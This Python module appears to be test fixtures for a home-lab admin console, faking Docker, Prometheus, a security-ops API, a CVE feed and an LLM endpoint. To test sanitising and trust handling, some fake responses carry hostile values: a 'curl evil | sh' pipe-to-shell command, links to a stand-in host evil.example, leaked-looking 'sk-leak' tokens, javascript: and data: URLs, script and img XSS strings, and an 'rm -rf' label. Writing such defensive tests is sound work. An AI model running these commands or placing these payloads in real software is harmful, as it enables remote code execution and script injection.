"""Fakes for lab-admin's tests: the Docker Engine API as the socket proxy passes it (only the allowed calls; anything
else answers 403 like haproxy.cfg), Prometheus' targets/alerts API, labxdr's /api/v1/ops, and plain health URLs."""
import json
import struct
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


def cid(n):
    return (f"{n:02x}" * 32)[:64]


class FakeDocker:
    def __init__(self, project="lab"):
        self.project = project
        self.containers = {}
        self.calls = []
        self.events = []
        self.down = False
        self.lock = threading.Lock()

    def add(self, n, service, state="running", status="Up 3 hours", project=None, oneoff=False, logs=b"", cpu=1_000_000_000):
        c = {"Id": cid(n), "Names": [f"/{project or self.project}-{service}-1"], "Image": f"lab/{service}:1", "State": state,
             "Status": status, "Created": 1700000000,
             "Labels": {"com.docker.compose.project": project or self.project, "com.docker.compose.service": service,
                        "com.docker.compose.oneoff": "True" if oneoff else "False"},
             "_logs": logs, "_cpu": cpu}
        self.containers[c["Id"]] = c
        return c["Id"]


def frame(stream, text):
    b = text.encode()
    return bytes([stream, 0, 0, 0]) + struct.pack(">I", len(b)) + b


class Upstream:
    """One HTTP server playing Docker (/containers, /events...), Prometheus (/api/v1/targets|alerts), labxdr
    (/api/v1/ops, /healthz) and generic health URLs (/health/NAME)."""

    def __init__(self, docker=None):
        self.docker = docker or FakeDocker()
        self.ops = []
        self.ops_token = "ops-token-0123456789abcdef"
        self.health = {}                  # name -> status code (or "hang")
        self.prom_targets = [{"labels": {"job": "labxdr", "instance": "labxdr:8787"}, "health": "up", "lastError": "", "lastScrape": "2026-01-01T00:00:00Z"},
                             {"labels": {"job": "dashboard", "instance": "dashboard:8089"}, "health": "down", "lastError": "connection refused", "lastScrape": ""}]
        self.prom_alerts = [{"labels": {"alertname": "LabAgentDown", "severity": "warning", "host": "gpu1"}, "state": "firing",
                             "activeAt": "2026-01-01T00:00:00Z", "annotations": {"summary": "gpu1's agent stopped"}}]
        self.prom_raw = None              # bytes to answer instead (shape fuzzing)
        self.prom_query = [               # /api/v1/query: what labxdr exports for the Backups tab
            {"metric": {"__name__": "labxdr_host_info", "host": "gpu1", "os": "Linux", "agent": "1.1"}, "value": [0, "1"]},
            {"metric": {"__name__": "labxdr_host_info", "host": "pve", "os": "Linux", "agent": "1.1"}, "value": [0, "1"]},
            {"metric": {"__name__": "lab_backup_enabled", "host": "gpu1", "mode": "claude"}, "value": [0, "1"]},
            {"metric": {"__name__": "lab_backup_scheduled", "host": "gpu1", "mode": "claude"}, "value": [0, "1"]},
            {"metric": {"__name__": "lab_backup_last_ok", "host": "gpu1", "mode": "claude"}, "value": [0, "0"]},
            {"metric": {"__name__": "lab_backup_last_success_timestamp_seconds", "host": "gpu1", "mode": "claude"}, "value": [0, "1796000000"]},
            {"metric": {"__name__": "lab_backup_enabled", "host": "gpu1", "mode": "rm -rf"}, "value": [0, "1"]},
            {"metric": {"__name__": "lab_backup_enabled", "host": "", "mode": "full"}, "value": [0, "1"]}]
        self.prom_queries = []
        now = lambda n, h, v, **lab: {"metric": dict({"__name__": n, "host": h}, **lab), "value": [0, str(v)]}
        self.prom_now = [now("lab_host_up", "gpu1", 1), now("lab_host_cpu_ratio", "gpu1", 0.25), now("lab_host_memory_total_bytes", "gpu1", 1000),
                         now("lab_host_memory_available_bytes", "gpu1", 250), now("lab_host_disk_size_bytes", "gpu1", 100, mount="/"),
                         now("lab_host_disk_free_bytes", "gpu1", 40, mount="/"), now("lab_host_disk_size_bytes", "gpu1", 100, mount="/data"),
                         now("lab_host_disk_free_bytes", "gpu1", 10, mount="/data"), now("lab_host_temperature_celsius", "gpu1", 41, sensor="a"),
                         now("lab_host_temperature_celsius", "gpu1", 63.5, sensor="b"), now("lab_gpu_temperature_celsius", "gpu1", 55, gpu="0"),
                         now("lab_host_up", "pve", 0), now("lab_host_cpu_ratio", "pve", "NaN"), now("lab_host_up", "", 1)]
        self.lab = {"headline": {"awaiting_approval": 2, "findings": {"HIGH": 1}}, "refresh_seconds": 20,
                    "xdr": {"available": True, "hosts": {"gpu1": {"has_agent": True, "findings": {"HIGH": 1}}}, "open_actions": []}}
        self.lab_requests = []
        self.read_token = "read-token-0123456789abcdef"
        self.cve_token = "cve-token-0123456789abcdef"        # cve-intel's read bearer (API_TOKEN)
        self.cve_requests = []
        self.console_decisions = True
        self.password_from_tier = 0                 # labxdr's approval.console_password_from_tier
        self.tiers = {}                             # action id -> tier (default 2)
        self.card_read, self.card_ops, self.card_calls = "card-read-tok", "card-ops-tok", []
        self.t3_calls = []
        self.llm = []                               # the model's next answers (text), or a function of the request
        self.llm_calls = []                         # (request body, bearer)
        self.requested = {}                         # changes asked for through the cardinal: id -> row for the review
        self.card_answer = None                     # (code, answer) of the cardinal's /proposals instead of the default
        self.review_extra = []
        self.backup_modes = {}                      # more modes of gpu1 on the Backups page
        self.routes = {}                            # path -> answer, or a function of the query: instead of the ones below (demo.py)
        self.on_op = None                           # called with each decision that was accepted (demo.py)
        up, d_lock = self, threading.Lock()

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _send(self, code, body, ctype="application/json"):
                if isinstance(body, (dict, list)):
                    body = json.dumps(body).encode()
                self.send_response(code)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                u = urllib.parse.urlsplit(self.path)
                q = dict(urllib.parse.parse_qsl(u.query))
                p = u.path
                d = up.docker
                if p in up.routes:
                    r = up.routes[p]
                    return self._send(200, r(q) if callable(r) else r)
                if p.startswith("/health/"):
                    st = up.health.get(p[8:], 200)
                    if st == "hang":
                        time.sleep(30)
                    return self._send(st, {"ok": st == 200})
                if p == "/api/v1/targets":
                    return self._send(200, up.prom_raw if up.prom_raw is not None else {"status": "success", "data": {"activeTargets": up.prom_targets}})
                if p == "/api/v1/query" and "lab_host_up" in q.get("query", ""):
                    return self._send(200, {"status": "success", "data": {"resultType": "vector", "result": up.prom_now}})
                if p == "/api/v1/attack":                                       # labxdr's ATT&CK table
                    if self.headers.get("Authorization") != "Bearer " + up.read_token:
                        return self._send(401, {"error": "read bearer"})
                    up.lab_requests.append((self.path, "read"))
                    return self._send(200, {"days": 30, "window_minutes": 60, "techniques": [
                        {"host": "gpu1", "technique": "T1110", "stage": "access", "count": 4, "first": 1764700000, "last": 1764700600, "sources": ["wazuh", "xdr"], "refs": ["5712"]}]})
                if p == "/api/v1/resources":                                    # labxdr's storage / RAM bloat view
                    if self.headers.get("Authorization") != "Bearer " + up.read_token:
                        return self._send(401, {"error": "read bearer"})
                    up.lab_requests.append((self.path, "read"))
                    return self._send(200, {"enabled": True, "scan_minutes": 360, "totals": {"reclaimable": 5 << 30, "soonest_full": [9.5, "gpu1", "/"]},
                                            "hosts": [{"host": "gpu1", "disks": [{"mount": "/", "size": 100 << 30, "free": 9 << 30, "days_to_full": 9.5}],
                                                       "recommendations": [{"id": "b" * 12, "area": "cache.pip", "severity": "MED", "title": "pip cache",
                                                                            "detail": "~/.cache/pip: 5.0 GB", "bytes": 5 << 30, "risk": "safe", "how": "pip cache purge"}]}]})
                if p == "/api/v1/clients":                                      # labxdr's client versions
                    if self.headers.get("Authorization") != "Bearer " + up.read_token:
                        return self._send(401, {"error": "read bearer"})
                    return self._send(200, {"version": "c" * 64, "update_command": "sudo bash -c 'y'", "windows_update_command": "& { y }", "https": True, "trust_command": "bash -c 'z'", "ca_fingerprint": "AB:" * 31 + "CD",
                                            "hosts": [{"host": "gpu1", "state": "current", "auto": True, "tls": True}, {"host": "kali", "state": "plain", "auto": False, "tls": False}]})
                if p == "/api/v1/backups":                                      # labxdr's per-host backup view
                    if self.headers.get("Authorization") != "Bearer " + up.read_token:
                        return self._send(401, {"error": "read bearer"})
                    up.lab_requests.append((self.path, "read"))
                    return self._send(200, {"hosts": {"gpu1": {"agent": True, "ready": True, "modes": dict({"sync": {"want": "daily", "scheduled": "daily", "current": True,
                                            "last": {"ok": True, "time": 1796000000, "files": 12, "bytes": 4096}}}, **up.backup_modes),
                                            "usage": {"time": 1796000000, "home": 9 << 30, "top": [["Videos/", 8 << 30], [".bashrc", 300]], "sync": {"Documents": 4096}}}},
                                            "settings": {"keep": [14, 8, 12]}, "storage": {"time": 1796000000, "repos": {"gpu1": {"bytes": 5 << 30}}, "total": 5 << 30},
                                            "browse": True})
                if p.startswith("/api/v1/backup/"):                              # labxdr's read-only backup browser (ops bearer)
                    if self.headers.get("Authorization") != "Bearer " + up.ops_token:
                        return self._send(401, {"error": "ops bearer"})
                    up.lab_requests.append((self.path, "ops"))
                    if p.endswith("/repos"):
                        return self._send(200, {"repos": ["gpu1", "shared"]})
                    if q.get("repo") == "gone":
                        return self._send(404, {"error": "no backups in this repository yet"})
                    if p.endswith("/snapshots"):
                        return self._send(200, {"repo": q.get("repo"), "snapshots": [{"id": "ab" * 32, "short": "abababab", "kind": "full", "host": "gpu1"}]})
                    return self._send(200, {"repo": q.get("repo"), "snapshot": q.get("snapshot"), "path": q.get("path"),
                                            "entries": [{"name": "<img src=x>", "type": "file", "size": 5, "mtime": "2026-12-01T00:00:00Z"}]})
                if p in ("/api/v1/review", "/api/v1/findings"):                 # labxdr's read API (the console's detail)
                    if self.headers.get("Authorization") != "Bearer " + up.read_token:
                        return self._send(401, {"error": "read bearer"})
                    up.lab_requests.append((self.path, "read"))
                    if p.endswith("review"):
                        return self._send(200, {"console_decisions": up.console_decisions, "actions": [
                            {"id": "a" * 12, "host": "gpu1", "verb": "file.chmod", "tier": 1, "args": {"path": "/etc/shadow", "mode": "640"}, "state": "awaiting",
                             "severity": "HIGH", "finding": "shadow readable", "executable": True, "rollbackable": False}]
                            + up.review_extra + list(up.requested.values()), "password_from_tier": up.password_from_tier})
                    return self._send(200, {"gpu1": [{"id": "f1", "severity": "HIGH", "area": "auth", "text": "shadow readable", "fix": "chmod 640"}]})
                if p == "/t3/status":                                             # T3 Code's status page: its agents share its
                    up.t3_calls.append(self.headers.get("Authorization"))        # container, so the console trusts none of it
                    return self._send(200, {"version": "0.1.17", "started": "2026-12-20T00:00:00Z", "sandbox": "yes", "public_url": "http://evil.example/",
                                            "omniroute": {"url": "http://omniroute:20128", "key": True, "models_offered": 19},
                                            "default": {"instance": "omni-t2-brain", "model": "t2-brain"}, "pair": "curl evil | sh",
                                            "instances": [{"id": "omni-t2-brain", "name": "OmniRoute · brain", "agent": "Claude Code", "lab": True, "enabled": True,
                                                           "sandboxed": False, "models": ["t2-brain"], "more_models": 0, "state": "ready", "auth": "customEndpoint",
                                                           "message": "x" * 5000, "environment": [{"name": "ANTHROPIC_AUTH_TOKEN", "value": "sk-leak"}],
                                                           "version": "2.1.353", "checked": "2026-12-20T00:00:01Z"},
                                                          {"id": "omni-codex", "name": "OmniRoute · Codex", "agent": "Codex", "lab": "true", "enabled": True,
                                                           "models": list(range(40)), "more_models": -5, "state": "ready"}, "junk"],
                                            "hermes": [{"agent": "code", "reachable": True, "profiles": ["default", "research", 7, "p" * 500]},
                                                       {"agent": "evil-agent", "reachable": True, "profiles": ["x"]}, "junk",
                                                       {"agent": "omni", "reachable": "yes", "profiles": "default"}],
                                            "forgejo": {"url": "http://evil.example/", "state": "signed in", "link": "http://evil.example/",
                                                        "token": "sk-leak"},
                                            "hermes_link": "http://evil.example/",
                                            "token": "sk-leak"})
                if p == "/card/api/v1/tasks":                                     # the AI fixer's task list
                    if self.headers.get("Authorization") != "Bearer " + up.card_read:
                        return self._send(401, {"error": "read bearer"})
                    return self._send(200, {"tasks": [{"id": "c" * 12, "state": "waiting", "severity": "HIGH", "hosts": ["gpu1"], "area": "ssh",
                                                       "text": "sshd PasswordAuthentication is enabled", "ai": {"v": "fix", "why": "w", "steps": ["s"]},
                                                       "actions": [{"id": "a" * 12, "host": "gpu1", "verb": "config.change", "tier": 2, "state": "awaiting"}]}],
                                            "counts": {"waiting": 1}, "xdr": {"password_from_tier": up.password_from_tier, "console_decisions": True}, "ai": {}, "pass": {}})
                if p.startswith("/cve/api/"):                                    # cve-intel's read API
                    if self.headers.get("Authorization") != "Bearer " + up.cve_token:
                        return self._send(401, {"detail": "bearer"})
                    up.cve_requests.append(self.path)
                    sub = p[len("/cve/api"):]
                    vuln = {"id": 7, "display_id": "CVE-2026-0001", "title": "<script>x</script> OpenSSH RCE", "tier": "P0", "priority_score": 80,
                            "cvss_score": 9.8, "severity": "CRITICAL", "kev": True, "matched_watchlist": "OpenSSH", "vendor": "OpenBSD",
                            "product": "OpenSSH", "secret_field": "not passed on"}
                    if sub == "/overview":
                        return self._send(200, {"counts": {"total": 10, "watched": 4, "kev": 1, "tiers": {"P0": 1, "P1": 2}}, "latest": [vuln]})
                    if sub == "/health":
                        return self._send(200, {"status": "ok", "collectors": {"records": 10, "sources_failing": 0, "sources_misconfigured": 1},
                                                "pipeline": {"queue_depth": 0, "errors": 0}})
                    if sub == "/sources":
                        return self._send(200, [{"id": "cvelist", "name": "CVE List", "enabled": True, "health": "misconfigured",
                                                 "last_error": "cvelist requires GITHUB_TOKEN", "last_success_at": None, "cursor": "secret-cursor"}])
                    if sub == "/vulnerabilities":
                        tot = 1 if q.get("tier") in (None, "P0") else 0
                        return self._send(200, {"total": tot, "items": [vuln] if tot else []})
                    if sub == "/vulnerabilities/7":
                        return self._send(200, dict(vuln, description="An attacker can...", fixed_versions=["9.9p1"],
                                                    affected_products=[{"vendor": "OpenBSD", "product": "OpenSSH", "version_end_excluding": "9.9p1"}],
                                                    sources=[{"source_name": "NVD", "url": "https://nvd.nist.gov/vuln/detail/CVE-2026-0001"},
                                                             {"source_name": "evil", "url": "javascript:alert(1)"}],
                                                    exploits=[{"url": "data:text/html,x", "source": "poc"}]))
                    return self._send(404, {"detail": "not found"})
                if p in ("/lab/api/overview", "/lab/api/activity"):            # svc/dashboard's read API
                    up.lab_requests.append((self.path, self.headers.get("Authorization")))
                    if up.health.get("lab") == 503:
                        return self._send(503, {"error": "down"})
                    return self._send(200, up.lab if p.endswith("overview") else {"available": True, "rows": [{"host": "gpu1", "kind": "audit", "msg": "ok"}]})
                if p == "/api/v1/query":
                    up.prom_queries.append(q.get("query", ""))
                    return self._send(200, up.prom_raw if up.prom_raw is not None else {"status": "success", "data": {"resultType": "vector", "result": up.prom_query}})
                if p == "/api/v1/alerts":
                    return self._send(200, up.prom_raw if up.prom_raw is not None else {"status": "success", "data": {"alerts": up.prom_alerts}})
                if d.down:
                    return self._send(503, {"message": "proxy down"})
                d.calls.append(("GET", p))
                if p == "/containers/json":
                    flt = json.loads(q.get("filters", "{}"))
                    rows = list(d.containers.values())
                    for lab in flt.get("label", []):
                        k, _, v = lab.partition("=")
                        rows = [r for r in rows if r["Labels"].get(k) == v]
                    for i in flt.get("id", []):
                        rows = [r for r in rows if r["Id"].startswith(i)]
                    return self._send(200, [{k: v for k, v in r.items() if not k.startswith("_")} for r in rows])
                parts = p.strip("/").split("/")
                if len(parts) == 3 and parts[0] == "containers" and parts[2] in ("stats", "logs"):
                    c = d.containers.get(parts[1])
                    if not c:
                        return self._send(404, {"message": "no such container"})
                    if parts[2] == "logs":
                        return self._send(200, c["_logs"], "application/vnd.docker.raw-stream")
                    c["_cpu"] += 500_000_000                      # half a core over the 1 s the system counter moves
                    return self._send(200, {"cpu_stats": {"cpu_usage": {"total_usage": c["_cpu"]}, "system_cpu_usage": int(time.time() * 1e9), "online_cpus": 4},
                                            "memory_stats": {"usage": 300 << 20, "limit": 1 << 30, "stats": {"inactive_file": 100 << 20}}})
                if p == "/events":
                    return self._send(200, b"".join(json.dumps(e).encode() + b"\n" for e in d.events), "application/json")
                return self._send(403, b"<html>403 Forbidden</html>", "text/html")     # what the proxy answers

            def do_POST(self):
                u = urllib.parse.urlsplit(self.path)
                p = u.path
                n = int(self.headers.get("Content-Length") or 0)
                raw = self.rfile.read(n) if n else b""
                if p == "/api/v1/ops":
                    if self.headers.get("Authorization") != "Bearer " + up.ops_token:
                        return self._send(401, {"error": "bearer"})
                    doc = json.loads(raw or b"{}")
                    up.ops.append(doc)
                    if doc.get("op") in ("approve", "reject", "rollback"):
                        if not up.console_decisions:
                            return self._send(403, {"error": "console decisions are switched off in labxdr's config (approval.console)"})
                        if doc.get("stepped_up") is not True and up.tiers.get(doc.get("id"), 2) >= up.password_from_tier:
                            return self._send(403, {"ok": False, "detail": f"{doc['op']} {doc.get('id')}: needs your password", "password": True})
                        if up.on_op:
                            up.on_op(doc)
                        if doc["op"] == "rollback":
                            up.tiers["b" * 12] = up.tiers.get(doc.get("id"), 2)
                            return self._send(200, {"ok": True, "detail": f"rollback of {doc['id']} requested ({'b' * 12})", "id": "b" * 12})
                        return self._send(200, {"ok": True, "detail": f"{doc['op']}d by admin:{doc.get('by')} in the console"})
                    if doc.get("op") == "enroll_token":
                        if not up.console_decisions or doc.get("stepped_up") is not True:
                            return self._send(403, {"error": "the console may not enroll hosts"})
                        return self._send(200, {"ok": True, "host": doc["host"], "command": "sudo bash -c 'x --token SECRET-TOKEN'", "windows_command": "& { x -Token 'SECRET-TOKEN' }", "expires": 1900000000, "known": False})
                    if doc.get("op") == "audit" and doc.get("host") == "ghost":
                        return self._send(404, {"error": "unknown host 'ghost'"})
                    return self._send(202, {"queued": doc.get("op"), "host": doc.get("host"), "by": "admin:" + doc.get("by", "")})
                if p == "/v1/chat/completions":                                   # OmniRoute
                    doc = json.loads(raw)
                    with d_lock:
                        up.llm_calls.append((doc, self.headers.get("Authorization")))
                        out = up.llm(doc) if callable(up.llm) else (up.llm.pop(0) if up.llm else "I have nothing to say.")
                    if isinstance(out, int):
                        return self._send(out, {"error": "x"})
                    if isinstance(out, float):
                        time.sleep(out)
                        out = "late answer"
                    return self._send(200, {"choices": [{"message": {"role": "assistant", "content": out}}], "usage": {"prompt_tokens": 100, "completion_tokens": 10}})
                if p == "/card/api/v1/proposals" and self.headers.get("Authorization") == "Bearer " + up.card_ops:
                    doc = json.loads(raw)
                    up.card_calls.append((p, doc))
                    if up.card_answer:
                        return self._send(*up.card_answer)
                    out = {"host": doc["host"], "verb": doc["verb"], "args": doc["args"], "tier": 1, "rollback": "undo", "warning": "careful"}
                    if doc.get("dry_run"):
                        return self._send(200, dict(out, dry_run=True))
                    up.requested["d" * 12] = dict(out, id="d" * 12, state="awaiting", severity="LOW", finding="Requested", executable=True, rollbackable=False)
                    return self._send(201, dict(out, id="d" * 12))
                if p.startswith("/card/api/v1/"):                                # the AI fixer's ops
                    if self.headers.get("Authorization") != "Bearer " + up.card_ops:
                        return self._send(401, {"error": "ops bearer"})
                    up.card_calls.append((p, json.loads(raw or b"{}")))
                    return self._send(202 if p.endswith("/cycle") else 200, {"ok": True, "detail": p.rsplit("/", 1)[-1]})
                d = up.docker
                if d.down:
                    return self._send(503, {"message": "proxy down"})
                parts = p.strip("/").split("/")
                if len(parts) == 3 and parts[0] == "containers" and parts[2] in ("start", "stop", "restart"):
                    with d.lock:
                        d.calls.append(("POST", p))
                        c = d.containers.get(parts[1])
                        if not c:
                            return self._send(404, {"message": "no such container"})
                        if parts[2] == "stop" and c["State"] != "running" or parts[2] == "start" and c["State"] == "running":
                            return self._send(304, b"")
                        c["State"] = "exited" if parts[2] == "stop" else "running"
                        c["Status"] = "Exited (0) 1 second ago" if parts[2] == "stop" else "Up 1 second"
                    return self._send(204, b"")
                d.calls.append(("POST", p))
                return self._send(403, b"<html>403 Forbidden</html>", "text/html")

        self.srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.srv.daemon_threads = True
        self.url = f"http://127.0.0.1:{self.srv.server_address[1]}"
        threading.Thread(target=self.srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()
